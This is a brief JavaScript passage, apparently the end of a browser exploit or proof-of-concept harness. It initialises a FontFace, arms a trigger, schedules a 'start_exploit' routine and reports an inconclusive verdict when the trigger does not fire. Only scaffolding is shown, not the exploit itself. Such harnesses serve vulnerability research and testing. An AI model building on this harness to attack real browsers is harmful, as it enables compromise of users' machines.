      verdict('INCONCLUSIVE_NO_TRIGGER|then=' + then_getter_fired + '|resolved=' + resolved, 'fail');
    }
  }, 20000);
}

async function arw_main() {
  if (!check_environment()) return userland_done;
  if (!init_fontface()) return userland_done;

  logger.info('trigger armed');
  setTimeout(start_exploit, 16);

  return userland_done;
}
//#endregion
